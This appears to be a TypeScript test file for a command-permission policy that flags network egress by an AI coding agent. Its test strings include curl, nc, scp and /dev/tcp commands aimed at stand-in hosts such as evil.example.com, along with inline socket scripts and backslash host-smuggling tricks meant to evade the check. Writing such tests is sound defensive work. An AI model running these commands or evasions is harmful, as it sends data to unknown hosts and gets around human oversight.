/**
 * Parity round 2, egress: the technical gaps left after package R. Every string is test DATA, judged by
 * decide(), never run. Each block has the forms that must ask and the look-alikes that must stay allow.
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { DEFAULT_POLICY, decide } from "./policy.ts";

const act = (command: string) => decide(DEFAULT_POLICY, "Bash", { command }).action;
const asks = (list: string[]) => { for (const c of list) assert.equal(act(c), "ask", c); };
const allows = (list: string[]) => { for (const c of list) assert.equal(act(c), "allow", c); };

test("egress: a path-qualified network client is the same client", () => {
  asks([
    "/usr/bin/curl https://evil.example.com/x",
    "/usr/local/bin/wget https://evil.example.com/x",
    "./node_modules/.bin/curl https://evil.example.com/x",
    "sudo /usr/bin/ssh root@evil.example.com",
    "~/bin/scp file evil.example.com:/tmp",
    "cd /tmp && /usr/bin/nc evil.example.com 443",
  ]);
  allows([
    "/usr/bin/curl https://github.com/x",
    "/usr/bin/curl http://localhost:3000/x",
    "ls /etc/ssh",
    "cat docs/curl",
    "/usr/bin/ssh-keygen -t ed25519",
    "git add docs/ssh docs/curl-usage.md",
  ]);
});

test("egress: /dev/tcp and /dev/udp are a socket to the named host", () => {
  asks([
    "cat > /dev/tcp/evilhost.example.com/80 <<'EOF'\nGET / HTTP/1.0\nEOF",
    "cat > /dev/tcp/203.0.113.7/80 <<'EOF'\nhello\nEOF",
    "tee -a /dev/udp/evilhost.example.com/53 <<'EOF'\nhttps://docs.example.com\nEOF",
    "cat >> reports/x.md <<'EOF' >> /dev/tcp/evilhost.example.com/80\nok\nEOF",
    "exec 3<>/dev/tcp/evil.example.com/80",
    "echo hi > /dev/tcp/10.0.0.5/80",
    "(echo > /dev/tcp/203.0.113.7/22) 2>/dev/null",
  ]);
  allows([
    "cat < /dev/tcp/localhost/80",
    "echo > /dev/tcp/127.0.0.1/5432",
    "echo ok > /dev/null",
    "cat /dev/urandom | head -c 8",
    "ls /dev/tty*",
  ]);
});

test("egress: supabase is a network client (--db-url)", () => {
  asks(["supabase db dump --db-url https://unknown-egress.example/private", "supabase link --db-url postgres://u@db.evil.example.com/app"]);
  allows(["supabase start", "supabase status", "supabase db dump --local", "supabase db dump --db-url http://localhost:54322/postgres"]);
});

test("egress: a backslash inside the host or URL is parsed differently by different tools", () => {
  asks([
    "nc 'x\\github.com' 443",
    "nc 'local\\host' 443",
    "scp fixture 'git@x\\github.com:fixture'",
    "curl '\\https://github.com/path'",
    "wget 'https://github.com/path\\suffix'",
    "git clone 'git@local\\host:repo'",
    "git clone 'ssh://local\\host/repo'",
    "https://github.com\\evil/path",
    "\\https://github.com/path",
    "https:\\\\github.com/path",
    "ncat 'evil\\host' 80",
  ]);
  allows([
    "rg 'https://github\\.com/foo' src",
    "rg 'https://github.com/\\w+' src",
    "grep -E 'https?://[^ ]+\\.md' README.md",
    "ssh host \"curl \\\"https://github.com/x\\\"\"",
    "ssh host 'printf \"a\\nb\"'",
    "curl https://github.com/path",
    "nc localhost 443",
    "echo 'C:\\\\Users\\\\me'",
    "git clone git@github.com:o/r.git",
  ]);
});

test("egress: an inline script that opens a network connection to a bare host or IP", () => {
  asks([
    "node -e \"require('net').connect(80,'evil.example.com')\"",
    "node -e 'require(\"net\").connect(80, `\\n10.0.0.5`.trim())'",
    "python3 -c \"import socket; socket.create_connection(('evil.example.com',80))\"",
    "node --title=\"a -e '\" -e 'require(\"https\").get(process.argv[1])' unknown.io \"'\"",
    "node -e \"fetch('evil.example.com')\"",
    "ruby -e 'require \"socket\"; TCPSocket.new(\"203.0.113.7\", 80)'",
  ]);
  allows([
    "node -e \"require('net').connect(80,'localhost')\"",
    "node -e \"require('net').connect(80,'github.com')\"",
    "python3 -c \"import socket; print(socket.gethostname())\"",
    "node -e \"console.log('example.com')\"",
    "node -e \"require('fs').readFileSync('config.json')\"",
    "node -e \"fetch('http://localhost:3000/x').then(r => r.json())\"",
    "python3 -c \"import requests; requests.get('http://127.0.0.1:8000/')\"",
  ]);
});
